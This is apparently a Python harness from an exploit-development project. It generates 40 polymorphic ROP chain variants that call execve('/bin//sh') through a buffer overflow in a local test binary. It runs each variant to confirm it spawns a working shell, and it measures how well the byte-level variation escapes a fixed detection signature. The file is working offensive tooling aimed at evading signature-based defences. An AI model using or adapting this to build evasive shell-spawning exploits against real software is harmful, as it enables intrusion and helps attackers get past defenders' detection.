"""
M8: verification/evaluation harness for polymorphic ROP chains.

Generates N independently-seeded variants of the same (command, data_addr)
execve chain via build_execve_chain's injected rng, and for each variant:
  - records a hash of the chain bytes, to count how many are byte-distinct
  - actually runs it against the real binary and checks it still spawns a
    working shell
  - on failure, captures the gadget trace (which address was picked for
    every role) and, if it segfaulted, the corefile's EIP/fault address --
    same corefile technique M5's pivot debugging used -- so a bad gadget
    choice can be matched back to the exact role that picked it
Also does a cheap, concrete stand-in for "a fixed signature wouldn't catch
this": picks one 8-byte window from the first variant and reports how many
of the other variants contain it anywhere at all.

Seeds are fixed (0..N-1), not fresh randomness, so this evaluation run
itself is reproducible -- a real exploit call would leave rng=None instead.
"""
import hashlib
import os
import random
import shutil
import tempfile

from pwn import process

from execve_chain import build_execve_chain, ChainError
from offset_finder import find_offset

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
BINARY = os.path.abspath(os.path.join(SCRIPT_DIR, '..', 'targets', 'vuln3-32'))

COMMAND = '/bin//sh'
DATA_ADDR = 0x080da060
N = 40


def run_payload(payload):
    original_cwd = os.getcwd()
    scratch_dir = tempfile.mkdtemp(dir=os.path.expanduser('~'))
    try:
        os.chdir(scratch_dir)
        with open('variant_payload', 'wb') as f:
            f.write(payload)
        p = process([BINARY, 'variant_payload'])
        p.sendline(b'id')
        p.sendline(b'exit')
        try:
            output = p.recvall(timeout=3)
        except EOFError:
            output = b''
        crash_info = None
        rc = p.poll()
        if rc is not None and rc < 0:
            try:
                core = p.corefile
                crash_info = (core.eip, core.fault_addr)
            except Exception:
                crash_info = None
        p.close()
        return output, crash_info
    finally:
        os.chdir(original_cwd)
        shutil.rmtree(scratch_dir, ignore_errors=True)


def describe_trace(trace):
    lines = []
    for role, gadget in trace:
        if isinstance(gadget, list):
            lines.append(f"    {role:12s} {[hex(a) for a in gadget]}")
        elif isinstance(gadget, dict):
            addr = gadget['addr']
            if 'dst' in gadget and 'src' in gadget:
                extra = f"dst={gadget['dst']} src={gadget['src']}"
            elif 'regs' in gadget:
                extra = f"regs={gadget['regs']}"
            elif 'reg' in gadget:
                extra = f"reg={gadget['reg']}"
            else:
                extra = ''
            lines.append(f"    {role:12s} @ 0x{addr:08x}  {extra}")
        else:
            lines.append(f"    {role:12s} @ 0x{gadget:08x}")
    return '\n'.join(lines)


def main():
    offset = find_offset(BINARY)
    print(f"offset = {offset}")

    chains = []
    traces = {}
    for seed in range(N):
        rng = random.Random(seed)
        trace = []
        try:
            chain = build_execve_chain(BINARY, COMMAND, DATA_ADDR, rng=rng, trace=trace)
        except ChainError as e:
            print(f"seed {seed}: ChainError: {e}")
            continue
        chains.append((seed, chain))
        traces[seed] = trace

    hashes = {}
    signature = chains[0][1][:8] if chains else b''
    signature_hits = 0
    success_count = 0
    failures = []

    for seed, chain in chains:
        h = hashlib.sha256(chain).hexdigest()
        hashes.setdefault(h, []).append(seed)

        if signature in chain:
            signature_hits += 1

        payload = b'A' * offset + chain
        output, crash_info = run_payload(payload)
        ok = b'uid=' in output
        success_count += int(ok)
        tag = 'OK' if ok else 'FAILED'
        crash_str = f"  EIP=0x{crash_info[0]:08x} fault=0x{crash_info[1]:08x}" if crash_info else ""
        print(f"seed {seed:3d}: chain={len(chain):4d} bytes  hash={h[:12]}  {tag}{crash_str}")
        if not ok:
            failures.append(seed)

    print()
    print(f"{len(chains)} variants generated")
    print(f"{len(hashes)}/{len(chains)} distinct byte-level variants")
    print(f"{success_count}/{len(chains)} functionally correct (spawned a shell)")
    print(f"variant #1's first-8-bytes window reappears in "
          f"{signature_hits}/{len(chains)} variants (including itself)")

    if failures:
        print(f"\n--- gadget trace for every failing seed ---")
        for seed in failures:
            print(f"\nseed {seed}:")
            print(describe_trace(traces[seed]))


if __name__ == '__main__':
    main()
